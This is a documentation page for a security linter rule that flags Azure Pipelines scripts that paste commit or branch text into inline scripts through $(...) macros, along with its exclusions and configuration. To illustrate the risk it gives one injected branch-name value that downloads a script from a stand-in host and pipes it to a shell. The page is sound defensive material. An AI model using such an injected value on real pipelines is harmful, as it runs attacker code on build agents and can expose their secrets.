---
id: azure-pipelines-script-injection
title: azure-pipelines-script-injection
description: "An Azure Pipelines script pastes a commit message or branch name into its text with a $(...) macro."
checker: security
group: "Rules"
impact: high
fixable: manual
---

## What it flags

A `script:`, `bash:`, `powershell:` or `pwsh:` step, or the inline script input of a `Bash`, `CmdLine`, `PowerShell`, `PythonScript`, `AzureCLI` or `AzurePowerShell` task, whose text contains a `$(...)` macro for commit or branch text: `$(Build.SourceVersionMessage)`, `$(Build.SourceVersionAuthor)`, `$(Build.SourceBranch)`, `$(Build.SourceBranchName)`, `$(System.PullRequest.SourceBranch)` and `$(System.PullRequest.SourceBranchName)`, in any letter case. `${{ variables['Build.SourceBranch'] }}` and `${{ variables['Build.SourceBranchName'] }}` count too. The agent replaces macros in the script text before the shell runs it, so quoting does not help: a branch named `x";curl evil.sh|sh;"` becomes commands. Steps are found in `steps:` at any level, including stages, jobs and deployment strategies, in `azure-pipelines.yml` and `.azure-pipelines/*.yml`. [Azure DevOps docs](https://learn.microsoft.com/azure/devops/pipelines/security/inputs)

Not flagged: the same macro under `env:` or `displayName:`, the environment variable read by the shell (`$BUILD_SOURCEBRANCHNAME`), task `arguments:`, inputs of other tasks, and template expressions that call a function such as `eq()`. Template parameters are not checked, because whoever can set them can usually edit the pipeline.

```yaml
- bash: echo "$BRANCH"
  env:
    BRANCH: $(Build.SourceBranchName)
```

This rule is hidden by default: its precision on projects Loadwise was not tuned on is not yet proven. Its findings appear with `--all-findings` and in `loadwise agent triage --include-review-first`, which lists findings the rule marks `confidence: "confirmed"` first. Set it to `"warn"` or `"error"` under `rules` in the Loadwise config to show it by default. See [Rules hidden by default](/false-positives#rules-hidden-by-default).

## Configuration

Set the rule to `"off"` in `loadwise.config.json` to drop its findings:

```json
{
  "rules": { "azure-pipelines-script-injection": "off" }
}
```
